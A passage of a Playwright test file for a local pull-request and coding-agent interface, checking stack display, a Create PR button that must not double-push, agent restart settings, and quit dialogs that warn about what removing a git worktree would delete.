// the list's head/base pairs, which is how git tells a parent from a child.
test('with no PR, the pane shows what git says the branch is built on, above what is built on it', { skip }, async () => {
  const onMine = [...STACK, { number: 15, title: 'On mine', headRefName: 'on-mine', baseRefName: 'mine', isDraft: false, url: `${REPO}/pull/15` }];
  const st = { ...status, branch: 'mine', pr: null };
  const p = await newPage({ prs: onMine, st, ready: '#pr-body .pr-row.here',
    below: { branch: 'mine', names: ['topic-2'], toDefault: false } });
  assert.equal(await p.locator('#pr-body .pr-into-label').textContent(), 'The stack branch mine is in, from main.');
  assert.deepEqual(await p.locator('#pr-body .pr-into > ul > li > .pr-row .pr-num').allTextContents(), ['#12']);
  assert.equal(await p.locator('#pr-body .pr-row.here code.branch').textContent(), 'mine');
  assert.equal(await p.locator('#pr-body li[aria-current="true"] > .pr-row code.branch').textContent(), 'mine');
  assert.deepEqual(await p.locator('#pr-body .pr-row.here + ul .pr-num').allTextContents(), ['#15']);
  assert.equal(p.belowAsked.branch, 'mine');
  assert.deepEqual(p.belowAsked.prs.at(-1), { headRefName: 'on-mine', baseRefName: 'mine' });
  await p.close();

  // Cut straight from main: no chain, but still what it is built on.
  const onMain = await newPage({ prs: onMine, st, ready: '#pr-body .pr-row.here',
    below: { branch: 'mine', names: [], toDefault: true } });
  assert.equal(await onMain.locator('#pr-body .pr-into-label').textContent(), 'The stack branch mine is in, from main.');
  assert.deepEqual(await onMain.locator('#pr-body .pr-row.here + ul .pr-num').allTextContents(), ['#15']);
  await onMain.close();
});

// With no list at all -- the first fetch still out, or every one failed -- the
// tab and the branch-only pane say so, rather than that the list is empty.
test('with no list of pull requests, the panes say there is none yet', { skip }, async () => {
  const fresh = await newPage({ prs: null });
  await fresh.locator('#pr-head .tab', { hasText: 'Stack' }).click();
  assert.equal(await fresh.locator('#pr-body .empty').textContent(), 'No list of open pull requests yet.');
  // No list to read a stack from, so no mark saying this one is in none.
  assert.equal(await fresh.locator('#pr-switch .stack-mark').count(), 0);
  await fresh.close();

  const alone = await newPage({ prs: null, st: { ...status, branch: 'topic-x', pr: null }, ready: '#pr-head .pr-branch-name' });
  assert.equal(await alone.locator('#pr-body .empty').textContent(), 'No list of open pull requests yet.');
  // And the switcher above it agrees, rather than saying no PRs are open.
  assert.equal(await alone.locator('#pr-switch .picker-value').textContent(), 'no list of pull requests yet');
  await openPicker(alone, 'pr-switch');
  assert.equal(await alone.locator(`${popOf('pr-switch')} .picker-none`).textContent(), 'no list of pull requests yet — type a number to check one out');
  await alone.close();
});

// The pane with no pull request, on the branch the fixture PR merges into.
// tools/no-pr.mjs drives this against the real remote; this is the part of it
// that needs no clone, so it runs on every `npm test`.
const onMain = { ...status, branch: 'main', pr: null };

test('with no PR, the PRs into this branch nest their stacks, and a dirty tree blocks only Switch', { skip }, async () => {
  const clean = await newPage({ prs: STACK, st: onMain, ready: '#pr-body .pr-into .pr-go' });
  assert.equal(await clean.locator('#pr-body .pr-into-label').textContent(), 'Pull requests into branch main');
  assert.equal(await clean.locator('#pr-body .pr-into-label code.branch').textContent(), 'main');
  assert.deepEqual(await clean.locator('#pr-body .pr-into > ul > li > .pr-row .pr-num').allTextContents(), ['#12']);
  assert.deepEqual(await clean.locator('#pr-body .pr-into ul ul .pr-num').allTextContents(), ['#13', '#14']);
  assert.equal(await clean.locator('#pr-body .pr-num', { hasText: '#12' }).getAttribute('href'), pr.url);
  const switched = [];
  await clean.route('**/api/pr/switch', (r) => {
    switched.push(r.request().postDataJSON().url);
    return r.fulfill({ json: status });
  });
  const sent = clean.waitForResponse('**/api/pr/switch');
  await clean.locator('#pr-body .pr-row', { hasText: '#13' }).locator('.pr-go').click();
  await sent;
  assert.deepEqual(switched, [`${REPO}/pull/13`]);
  await clean.close();

  const dirty = await newPage({ prs: STACK, st: { ...onMain, dirtyFiles: ['README.md'] }, ready: '#pr-body .pr-into .pr-go' });
  const go = await dirty.$$eval('#pr-body .pr-go', (bs) => bs.map((b) => [b.disabled, b.title]));
  assert.deepEqual(go, Array(3).fill([true, 'Commit or stash your changes first']));
  assert.deepEqual(await dirty.$$eval('#pr-body .pr-num', (as) => as.map((a) => a.getAttribute('href'))),
    STACK.map((p) => p.url));
  await dirty.close();
});

// On main the issues and milestones are how you pick what to work on next, and
// in the body they sat under the whole list of PRs, off the bottom with a dozen
// open. The head does not scroll, and it is the pull request head's own rows,
// in HEAD_ORDER, with the branch where the title goes.
test('with no PR, the head names the branch and carries the way out', { skip }, async () => {
  const p = await newPage({ prs: STACK, st: onMain, ready: '#pr-head .pr-branch-name' });
  assert.equal(await p.locator('#pr-head .pr-branch-name').textContent(), 'main');
  assert.equal(await p.locator('#pr-head .pr-title').count(), 0, 'the drivers read .pr-title as a PR on screen');
  assert.match(await p.locator('#pr-head .pr-note').textContent(), /^Default branch/);
  assert.deepEqual(await p.locator('#pr-head .pr-links a').allTextContents(),
    ['issues', 'pulls', 'milestones', 'heal-data-stewards/heal-vlmd-AI-pipeline']);
  assert.equal(await p.locator('#pr-head .pr-links .primary').count(), 0, 'no Create PR on the default branch');
  assert.equal(await p.locator('#pr-head .pr-links > .pr-repo').count(), 1);
  assert.equal(await p.locator('#pr-body .pr-ways, #pr-body .pr-repo').count(), 0);
  const order = await p.$$eval('#pr-head > *', (els) => els.map((e) => e.className.split(' ')[0]));
  assert.deepEqual(order, ['pr-branch-name', 'pr-note', 'meta'], order.join(' | '));
  await p.close();

  // A branch nothing merges into says so, rather than leaving the body blank.
  // And one that can have a PR gets Create PR where a PR's head has its own
  // filled button, with no dot beside it.
  // Waited for, not read: until the list lands the pane says it has none.
  const alone = await newPage({ st: { ...status, branch: 'topic-x', pr: null }, ready: '#pr-head .pr-branch-name' });
  await alone.locator('#pr-body .empty', { hasText: 'No pull requests into branch topic-x.' }).waitFor();
  assert.deepEqual(await alone.$$eval('#pr-head .pr-links > :not(.sep, .pr-repo)', (els) => els.map((e) => `${e.tagName} ${e.textContent}`)),
    ['BUTTON Create PR', 'A issues', 'A pulls', 'A milestones']);
  assert.equal(await alone.locator('#pr-head .pr-links .sep').count(), 2);
  await alone.route('**/api/pr/create', (r) => r.fulfill({ json: { url: 'about:blank', pushed: false } }));
  const created = alone.waitForRequest('**/api/pr/create');
  await alone.locator('#pr-head .pr-links button.primary').click();
  await created;
  await alone.close();
});

// The pane with no PR is redrawn on every poll, and a push can take longer than
// one. The button used to be disabled only where it was clicked, so the redraw
// put an enabled one back, and a second click pushed and opened a second tab.
test('Create PR stays disabled through a poll while the first click is pushing', { skip }, async () => {
  const p = await newPage({ st: { ...status, branch: 'topic-x', pr: null }, ready: '#pr-head .pr-branch-name' });
  let release;
  const held = new Promise((res) => { release = res; });
  let asked = 0;
  await p.route('**/api/pr/create', async (r) => {
    asked += 1;
    await held;
    await r.fulfill({ json: { url: 'about:blank', pushed: true } });
  });
  const button = p.locator('#pr-head .pr-links button.primary');
  const first = p.waitForRequest('**/api/pr/create');
  await button.click();
  await first;
  const polled = p.waitForResponse('**/api/status');
  await p.click('#pr-refresh');
  await polled;
  assert.equal(await button.isDisabled(), true, 'a poll put an enabled Create PR back');
  await button.click({ force: true });
  release();
  await p.locator('#pr-head .pr-links button.primary:not([disabled])').waitFor();
  assert.equal(asked, 1);
  await p.close();
});

// Create PR on a branch stacked on another opens a compare page against that
// branch (compareBase in server.js), and says so, since a compare page used
// to be against the default branch. Against the default branch, nothing is said.
test('Create PR says when it compares against the branch below, not the default branch', { skip }, async () => {
  const p = await newPage({ st: { ...status, branch: 'impl', pr: null }, ready: '#pr-head .pr-branch-name' });
  let answer = { url: 'about:blank', pushed: true, base: 'idea' };
  await p.route('**/api/pr/create', (r) => r.fulfill({ json: answer }));
  const button = p.locator('#pr-head .pr-links button.primary');
  await button.click();
  await p.locator('#toast:not([hidden])', { hasText: 'Pushed this branch to origin first. Comparing against idea, the branch this is built on.' }).waitFor();
  answer = { url: 'about:blank', pushed: true, base: status.defaultBranch };
  await p.locator('#pr-head .pr-links button.primary:not([disabled])').click();
  await p.locator('#toast:not([hidden])', { hasText: /^Pushed this branch to origin first\.$/ }).waitFor();
  await p.close();
});

// A setting sessionArgs will not take closes the socket before any spawn, so the
// terminal has to say that rather than that an agent exited.
test('a refused start says why', { skip }, async () => {
  const p = await newPage({ pty: (ws) => ws.close({ code: 1008, reason: 'bad session settings' }) });
  await p.locator('#term-exit').waitFor({ state: 'visible' });
  await p.locator('#term-host .xterm-rows', { hasText: '[refused: bad session settings]' }).waitFor();
  await p.close();
});

// The bar is the one way back once the agent is gone, so what it sends is what
// matters: starting the agent again is a new socket carrying the settings
// (sessionArgs in server.js turns them into flags), and Quit asks before a quit
// that costs something. The mock closes each socket the way an exiting agent
// does.
test('when the agent exits, starting it again reconnects with the chosen settings, and Quit asks first', { skip }, async () => {
  const urls = [];
  let second;
  const p = await newPage({ whoami: { model: 'sonnet', effort: 'low' }, pty: (ws) => {
    urls.push(new URL(ws.url()).search);
    if (urls.length === 1) ws.close();
    else second = ws;
  } });
  const bar = p.locator('#term-exit');
  await bar.waitFor({ state: 'visible' });
  // Quit is first in the bar and red; Start is the filled one and holds focus,
  // so Enter starts again rather than asking about quitting (2026-10-07).
  assert.equal(await p.getAttribute('#term-quit', 'class'), 'danger');
  assert.equal(await p.getAttribute('#term-start', 'class'), 'primary');
  assert.equal(await p.evaluate(() => document.activeElement.id), 'term-start');
  // Filled with what the command line started it with, not left blank -- by a
  // fetch that can land after the bar shows, so waited on.
  await p.waitForFunction(() => document.querySelector('#term-exit [name=model]').value === 'sonnet');
  assert.equal(await p.inputValue('#term-exit [name=effort]'), 'low');
  await p.fill('#term-exit [name=model]', 'opus');
  await p.selectOption('#term-exit [name=effort]', 'high');
  assert.equal(await p.isChecked('#term-exit [name=continue]'), false, 'continue ticked by default');
  await p.check('#term-exit [name=continue]');
  await p.click('#term-start');
  // Hidden on the click, before the new socket reaches the mock -- so wait on the socket.
  for (let i = 0; urls.length < 2 && i < 100; i++) await p.waitForTimeout(50);
  assert.equal(await bar.isHidden(), true);
  assert.deepEqual(urls, ['', '?model=opus&effort=high&continue=on']);

  second.close();
  await bar.waitFor({ state: 'visible' });
  // That start counts as one: the next exit offers what it chose.
  assert.equal(await p.inputValue('#term-exit [name=model]'), 'opus');
  assert.equal(await p.inputValue('#term-exit [name=effort]'), 'high');
  const asked = [];
  await p.route('**/api/quit', (r) => {
    const body = r.request().postDataJSON();
    asked.push(body);
    return r.fulfill({ json: body.force ? { quit: true } : { risk: ['2 uncommitted files'] } });
  });
  p.once('dialog', (d) => { asked.push(d.message()); d.accept(); });
  await p.click('#term-quit');
  await p.waitForSelector('#dead:modal');
  assert.equal(await bar.isHidden(), true, 'the bar its Quit was in goes with it');
  assert.deepEqual(asked, [{}, 'Quit prcoder? 2 uncommitted files.', { force: true }]);
  await p.close();
});

// In a worktree the quit has a third answer, so the question is a box of the
// page's own: what quitting costs, what removing the worktree would delete,
// and three buttons. The server is told which, in one of two words.
test('a quit in a worktree asks whether to remove it, keep it, or not quit', { skip }, async () => {
  const p = await newPage({ pty: (ws) => ws.close() });
  await p.locator('#term-exit').waitFor({ state: 'visible' });
  const asked = [];
  const worktree = { name: 'topic', path: '/w/topic', lose: ['1 untracked file', 'ignored .env, node_modules/', '2 queue items'] };
  await p.route('**/api/quit', (r) => {
    const body = r.request().postDataJSON();
    asked.push(body);
    return r.fulfill({ json: body.force ? { quit: true } : { risk: ['2 unpushed commits'], worktree } });
  });
  p.on('dialog', (d) => { asked.push(`a browser dialog: ${d.message()}`); d.dismiss(); });
  await p.click('#term-quit');
  await p.waitForSelector('#leave:modal');
  assert.equal(await p.locator('#leave-risk').textContent(), 'Quitting: 2 unpushed commits.');
  assert.equal(await p.locator('#leave-lose').textContent(),
    'Removing /w/topic deletes what git does not have: 1 untracked file, ignored .env, node_modules/, 2 queue items. Its branch and commits stay.');
  assert.deepEqual(await p.locator('#leave button').allTextContents(), ['Quit and remove the worktree', 'Quit and keep it', "Don't quit"]);
  // A stray Enter must not be the answer that deletes.
  assert.equal(await p.evaluate(() => document.activeElement.textContent), "Don't quit");
  // Escape, and the third button, are no quit: nothing more is asked of the server.
  await p.keyboard.press('Escape');
  await p.waitForSelector('#leave:not([open])', { state: 'attached' });
  await p.click('#term-quit');
  await p.waitForSelector('#leave:modal');
  await p.locator('#leave button', { hasText: "Don't quit" }).click();
  await p.waitForSelector('#leave:not([open])', { state: 'attached' });
  assert.deepEqual(asked, [{}, {}]);
  assert.equal(await p.locator('#dead').evaluate((d) => d.open), false);
  // Keep, then on a fresh page remove: each quits, saying which.
  await p.click('#term-quit');
  await p.locator('#leave button', { hasText: 'Quit and keep it' }).click();
  await p.waitForSelector('#dead:modal');
  assert.deepEqual(asked.at(-1), { force: true, worktree: 'keep', lose: worktree.lose });
  assert.equal(await p.locator('#dead-worktree').isVisible(), false, 'kept: nothing to say about it');
  await p.close();

  const q = await newPage({ pty: (ws) => ws.close() });
  await q.locator('#term-exit').waitFor({ state: 'visible' });
  const sent = [];
  await q.route('**/api/quit', (r) => {
    const body = r.request().postDataJSON();
    sent.push(body);
    // The first Remove finds a file written while the box was up, and the
    // server answers it with the question again, as POST /api/quit does.
    if (!body.force) return r.fulfill({ json: { risk: [], worktree: { ...worktree, lose: [] } } });
    if (!body.lose.length) return r.fulfill({ json: { risk: [], worktree: { ...worktree, lose: ['1 untracked file'] } } });
    return r.fulfill({ json: { quit: true, removed: '/w/topic' } });
  });
  await q.click('#term-quit');
  await q.waitForSelector('#leave:modal');
  assert.equal(await q.locator('#leave-risk').isVisible(), false, 'nothing to say about the quit itself');
  assert.equal(await q.locator('#leave-lose').textContent(), '/w/topic has nothing git does not have. Its branch and commits stay.');
  await q.locator('#leave button', { hasText: 'Quit and remove the worktree' }).click();
  await q.locator('#leave-lose', { hasText: '1 untracked file' }).waitFor();
  assert.equal(await q.locator('#leave').evaluate((d) => d.open), true, 'asked again, naming what is new');
  await q.locator('#leave button', { hasText: 'Quit and remove the worktree' }).click();
  await q.waitForSelector('#dead:modal');
  assert.deepEqual(sent, [{}, { force: true, worktree: 'remove', lose: [] }, { force: true, worktree: 'remove', lose: ['1 untracked file'] }]);
  // Commits on its branch that no remote has stay, and the box says so: it
  // is the reason a worktree with nothing to lose is asked about at all.
  const u = await newPage({ pty: (ws) => ws.close() });
  await u.locator('#term-exit').waitFor({ state: 'visible' });
  await u.route('**/api/quit', (r) => r.fulfill({ json: { risk: [], worktree: { ...worktree, lose: [], unpushed: 2 } } }));
  await u.click('#term-quit');
  await u.waitForSelector('#leave:modal');
  assert.equal(await u.locator('#leave-lose').textContent(),
    '/w/topic has nothing git does not have. Its branch stays, with 2 commits that are on no remote.');
  await u.close();
  // The page that has just lost its server says what went with it.
  assert.equal(await q.locator('#dead-worktree').textContent(), 'Its worktree, /w/topic, was removed with it. The branch and its commits are kept.');
  assert.equal(await p.isClosed(), true);
  await q.close();
});

// The fill is a fetch, so it can land after you have typed into the bar; it
// must not take that back. And an effort the select has no option for still
// shows, rather than reading "as started".
test('the exit bar\'s late fill keeps what was typed, and shows an effort it has no option for', { skip }, async () => {
  let answer;
  const late = new Promise((resolve) => { answer = resolve; });
  const p = await newPage({
    whoami: async (r) => { await late; return r.fulfill({ json: { started: { model: 'sonnet', effort: 'extreme' } } }); },
    pty: (ws) => ws.close(),
  });
  await p.locator('#term-exit').waitFor({ state: 'visible' });
  await p.fill('#term-exit [name=model]', 'opus');
  answer();
  await p.waitForFunction(() => document.querySelector('#term-exit [name=effort]').value === 'extreme');
  assert.equal(await p.inputValue('#term-exit [name=model]'), 'opus');
  await p.close();
});
